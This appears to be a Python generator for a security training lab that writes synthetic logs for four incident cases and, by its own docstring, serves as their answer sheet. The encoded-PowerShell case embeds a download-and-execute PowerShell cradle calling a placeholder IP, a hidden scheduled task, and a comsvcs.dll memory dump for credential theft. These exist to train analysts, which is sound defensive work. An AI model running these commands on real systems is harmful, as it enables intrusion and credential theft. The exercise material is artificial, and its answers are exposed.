"""Write the log data for the four investigations: investigations/<case>/data.json.

Note for the owner: this file is the answer sheet for the two cases you investigate. Read it afterwards.
"""

import json
import random
from datetime import timedelta

from lab import logs
from lab.generate import dump, encode, failures
from lab.rules import ROOT


def background(rng, now, tables=("SigninLogs", "OfficeActivity")):
    """Normal activity from the start of the previous day until now."""
    day = now.replace(hour=0, minute=0, second=0)
    rows = {table: [] for table in tables}
    for start in (day - timedelta(days=1), day):
        if "SigninLogs" in tables:
            rows["SigninLogs"] += logs.usual_signins(rng, start, until=now)
        if "OfficeActivity" in tables:
            for user in logs.USERS:
                for operation in rng.sample(["MailItemsAccessed", "Send", "MoveToDeletedItems"], 2):
                    time = start + timedelta(hours=9) + logs.jitter(rng, 28000)
                    if time < now:
                        rows["OfficeActivity"].append(logs.office(rng, time, user, operation, logs.OFFICE_IP))
    return rows


def password_spray_takeover(rng):
    now = logs.parse("2026-03-03T09:30:00+00:00")
    day = now.replace(hour=0, minute=0)
    tables = background(rng, now) | {"AuditLogs": []}
    # The victim is a new starter: no MFA method yet, and no normal sign-in this morning.
    tables["SigninLogs"] = [
        row
        for row in tables["SigninLogs"]
        if not (row["UserPrincipalName"] == logs.upn("o.hughes") and row["TimeGenerated"] > logs.stamp(day))
    ]
    signins, audit, office = tables["SigninLogs"], tables["AuditLogs"], tables["OfficeActivity"]
    spray_ip, browser_ip = "192.0.2.44", "192.0.2.61"

    def smtp(time, user, result):
        signins.append(
            logs.signin(rng, time, user, spray_ip, logs.BUCHAREST, result, client="Authenticated SMTP", agent="")
        )

    users = rng.sample([u for u in logs.USERS if u != "o.hughes"], 23)
    users.insert(18, "o.hughes")
    for attempt in range(2):
        for number, user in enumerate(users):
            if attempt == 1 and number > 6:
                break
            time = day + timedelta(hours=2, minutes=5 + 48 * attempt, seconds=95 * number) + logs.jitter(rng, 30)
            smtp(time, user, "0" if user == "o.hughes" else "50126")

    def victim(hour, minute, result, app="OfficeHome"):
        time = day + timedelta(hours=hour, minutes=minute) + logs.jitter(rng, 40)
        signins.append(
            logs.signin(rng, time, "o.hughes", browser_ip, logs.BUCHAREST, result, app=app, mfa=result != "50079")
        )
        return time

    victim(3, 5, "50079")
    registered = day + timedelta(hours=3, minutes=7, seconds=12)
    audit.append(
        logs.audit(
            rng,
            registered,
            "User registered security info",
            "UserManagement",
            "o.hughes",
            browser_ip,
            targets=[
                {"id": logs.fixed_id(logs.upn("o.hughes")), "type": "User", "userPrincipalName": logs.upn("o.hughes")}
            ],
            details=[{"key": "AuthenticationMethod", "value": "Authenticator App"}],
        )
    )
    victim(3, 8, "0")
    victim(3, 19, "0", "Office 365 SharePoint Online")
    for minute in (10, 12, 15):
        time = day + timedelta(hours=3, minutes=minute) + logs.jitter(rng, 50)
        office.append(logs.office(rng, time, "o.hughes", "MailItemsAccessed", browser_ip))
    names = ["Supplier bank details.xlsx", "Payment run February.xlsx", "Payroll contacts.xlsx", "Budget 2026.xlsx"]
    for number, name in enumerate(names):
        time = day + timedelta(hours=3, minutes=20 + 2 * number) + logs.jitter(rng, 50)
        office.append(
            logs.office(
                rng,
                time,
                "o.hughes",
                "FileDownloaded",
                browser_ip,
                "SharePoint",
                "SharePointFileOperation",
                SourceFileName=name,
                Site_Url="https://pennine.example/sites/Finance/",
            )
        )
    # The real user arrives. The prompts go to the attacker's phone.
    signins += failures(
        rng, day + timedelta(hours=8, minutes=52), 70, 3, "o.hughes", logs.OFFICE_IP, logs.MANCHESTER, "500121"
    )
    return {"now": logs.stamp(now), "alert_at": "2026-03-03T03:00:00Z", "rule": "legacy_auth_signin", "tables": tables}


def oauth_consent_abuse(rng):
    now = logs.parse("2026-03-10T15:00:00+00:00")
    day = now.replace(hour=0)
    tables = background(rng, now) | {"AuditLogs": []}
    audit, office = tables["AuditLogs"], tables["OfficeActivity"]
    app_name, app_id, app_ip = "Document Viewer Pro", "c2a1b6f4-77de-4b0f-a4c5-0e9d3b1f7a10", "192.0.2.90"
    scopes = "openid offline_access Mail.Read Files.Read.All"

    def grant(hour, minute, user, ip, first=False):
        time = day + timedelta(hours=hour, minutes=minute)
        correlation = logs.new_id(rng)
        app = {"id": app_id, "displayName": app_name, "type": "ServicePrincipal", "modifiedProperties": []}
        if first:
            audit.append(
                logs.audit(
                    rng,
                    time,
                    "Add service principal",
                    "ApplicationManagement",
                    user,
                    ip,
                    targets=[app],
                    correlation=correlation,
                )
            )
        audit.append(
            logs.audit(
                rng,
                time + timedelta(seconds=1),
                "Add delegated permission grant",
                "ApplicationManagement",
                user,
                ip,
                targets=[app],
                correlation=correlation,
            )
        )
        audit.append(
            logs.consent(rng, time + timedelta(seconds=2), user, ip, app_name, app_id, scopes, correlation=correlation)
        )

    grant(11, 14, "f.begum", logs.OFFICE_IP, first=True)
    grant(11, 41, "i.khan", logs.home_ip("i.khan"))
    audit.append(
        logs.consent(
            rng,
            day + timedelta(hours=10, minutes=2),
            "s.ahmed",
            logs.OFFICE_IP,
            "Room Booker",
            "5d0c1f5e-0f6a-4c3e-9d53-6c1f0a7be002",
            "openid profile offline_access User.Read",
        )
    )
    for user, hour, minute, count in (("f.begum", 11, 17, 6), ("i.khan", 11, 44, 4)):
        for number in range(count):
            time = day + timedelta(hours=hour, minutes=minute + 9 * number) + logs.jitter(rng, 200)
            office.append(logs.office(rng, time, user, "MailItemsAccessed", app_ip, ClientAppId=app_id))
    for number, name in enumerate(["Contract - Northgate.docx", "Tender pricing 2026.xlsx", "Board pack March.pdf"]):
        time = day + timedelta(hours=12, minutes=20 + number)
        office.append(
            logs.office(
                rng,
                time,
                "f.begum",
                "FileDownloaded",
                app_ip,
                "SharePoint",
                "SharePointFileOperation",
                ClientAppId=app_id,
                SourceFileName=name,
                Site_Url="https://pennine.example/sites/Sales/",
            )
        )
    return {"now": logs.stamp(now), "alert_at": "2026-03-10T12:00:00Z", "rule": "oauth_app_consent", "tables": tables}


def business_email_compromise(rng):
    now = logs.parse("2026-03-17T14:00:00+00:00")
    day = now.replace(hour=0)
    tables = background(rng, now)
    signins, office = tables["SigninLogs"], tables["OfficeActivity"]
    ip, user = "192.0.2.120", "m.oconnor"
    monday = day - timedelta(days=1)
    signins += [
        logs.signin(rng, monday + timedelta(hours=16, minutes=21), user, ip, logs.LONDON, "50126"),
        logs.signin(rng, monday + timedelta(hours=16, minutes=22), user, ip, logs.LONDON, mfa=True),
        logs.signin(rng, day + timedelta(hours=10, minutes=47), user, ip, logs.LONDON, mfa=True),
    ]
    for minute in (25, 31, 38, 44):
        office.append(logs.office(rng, monday + timedelta(hours=16, minutes=minute), user, "MailItemsAccessed", ip))
    office.append(
        logs.exchange_setting(
            rng,
            monday + timedelta(hours=16, minutes=52),
            user,
            "New-InboxRule",
            ip,
            {
                "Name": ".",
                "SubjectOrBodyContainsWords": "invoice;payment;bank",
                "ForwardTo": "m.oconnor.pennine@mailbox.example",
                "MoveToFolder": "RSS Feeds",
                "MarkAsRead": "True",
            },
        )
    )

    def mail(hour, minute, operation, sender_ip, subject):
        item = json.dumps({"Subject": subject})
        office.append(
            logs.office(rng, day + timedelta(hours=hour, minutes=minute), user, operation, sender_ip, Item=item)
        )

    mail(9, 12, "Send", logs.OFFICE_IP, "RE: Site visit Thursday")
    mail(10, 58, "Send", ip, "RE: Invoice 20871 - updated bank details")
    mail(11, 1, "HardDelete", ip, "RE: Invoice 20871 - updated bank details")
    mail(11, 36, "Send", ip, "RE: Invoice 20871 - updated bank details")
    mail(11, 37, "HardDelete", ip, "RE: Invoice 20871 - updated bank details")
    alert = [
        {
            "Time": "2026-03-16T17:00:00Z",
            "Title": "Mailbox forwarding to an external domain",
            "Account": logs.upn(user),
            "Source": "Synthetic alert, stands in for your rule until it is finished",
        }
    ]
    return {"now": logs.stamp(now), "alert": alert, "tables": tables}


def encoded_powershell(rng):
    now = logs.parse("2026-03-24T13:30:00+00:00")
    day = now.replace(hour=0)
    tables = {"DeviceProcessEvents": logs.usual_processes(rng, day + timedelta(hours=9), 240), "SecurityEvent": []}
    rows = tables["DeviceProcessEvents"]
    device, user, folder = "LT-114", "n.shah", r"C:\Windows\System32\WindowsPowerShell\v1.0"
    office_folder = r"C:\Program Files\Microsoft Office\root\Office16"

    def run(host, minute, second, owner, name, command, parent, where=r"C:\Windows\System32", pid=None, parent_id=None):
        time = day + timedelta(hours=11, minutes=minute, seconds=second)
        rows.append(
            logs.process(rng, time, host, owner, name, command, parent, where, process_id=pid, parent_id=parent_id)
        )

    inventory = encode("Get-CimInstance Win32_OperatingSystem | Select-Object Version")
    for number in range(1, 9):
        run(
            f"LT-{100 + number}",
            3 * number,
            5,
            "system",
            "powershell.exe",
            f"powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand {inventory}",
            "AgentExecutor.exe",
            folder,
        )

    stage = encode("IEX (New-Object Net.WebClient).DownloadString('http://192.0.2.77/a')")
    run(device, 6, 2, user, "OUTLOOK.EXE", '"OUTLOOK.EXE"', "explorer.exe", office_folder, 4120, 3300)
    run(
        device,
        8,
        40,
        user,
        "WINWORD.EXE",
        '"WINWORD.EXE" /n "Delivery note 55120.docm"',
        "OUTLOOK.EXE",
        office_folder,
        5216,
        4120,
    )
    run(
        device,
        9,
        3,
        user,
        "powershell.exe",
        f"powershell.exe -nop -w hidden -enc {stage}",
        "WINWORD.EXE",
        folder,
        6044,
        5216,
    )
    run(device, 10, 15, user, "whoami.exe", "whoami.exe /all", "powershell.exe", pid=6310, parent_id=6044)
    run(
        device,
        10,
        31,
        user,
        "net.exe",
        'net.exe group "Domain Admins" /domain',
        "powershell.exe",
        pid=6342,
        parent_id=6044,
    )
    run(
        device,
        14,
        7,
        user,
        "schtasks.exe",
        r'schtasks.exe /create /tn "OneDrive Sync Check" /sc hourly '
        r'/tr "powershell.exe -w hidden -File C:\Users\n.shah\AppData\Local\sync.ps1"',
        "powershell.exe",
        pid=6688,
        parent_id=6044,
    )
    run(
        device,
        21,
        49,
        user,
        "rundll32.exe",
        r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 712 C:\Temp\d.bin full",
        "powershell.exe",
        pid=7012,
        parent_id=6044,
    )

    def logon(minute, event_id, activity, computer, account, address):
        tables["SecurityEvent"].append(
            logs.security(
                day + timedelta(hours=11, minutes=minute),
                event_id,
                activity,
                computer,
                TargetUserName=account,
                LogonType=3,
                IpAddress=address,
            )
        )

    logon(2, 4624, "An account was successfully logged on.", "SRV-FILE01", "n.shah", "10.20.4.114")
    logon(16, 4624, "An account was successfully logged on.", "SRV-FILE01", "b.jones", "10.20.4.102")
    logon(26, 4625, "An account failed to log on.", "SRV-FILE01", "adm-r.clarke", "10.20.4.114")
    logon(27, 4625, "An account failed to log on.", "SRV-DC01", "adm-r.clarke", "10.20.4.114")
    alert = [
        {
            "Time": "2026-03-24T12:00:00Z",
            "Title": "Encoded PowerShell command",
            "Host": f"{device}.{logs.DOMAIN}",
            "Source": "Synthetic alert, stands in for your rule until it is finished",
        }
    ]
    return {"now": logs.stamp(now), "alert": alert, "tables": tables}


CASES = {
    "password-spray-takeover": password_spray_takeover,
    "oauth-consent-abuse": oauth_consent_abuse,
    "business-email-compromise": business_email_compromise,
    "encoded-powershell": encoded_powershell,
}


def build(case):
    data = CASES[case](random.Random(case))
    for rows in data["tables"].values():
        rows.sort(key=lambda row: row["TimeGenerated"])
    return {"note": "Synthetic data from lab/incidents.py", **data}


def write_all():
    for case in CASES:
        folder = ROOT / "investigations" / case
        folder.mkdir(parents=True, exist_ok=True)
        (folder / "data.json").write_text(dump(build(case)))
    return len(CASES)
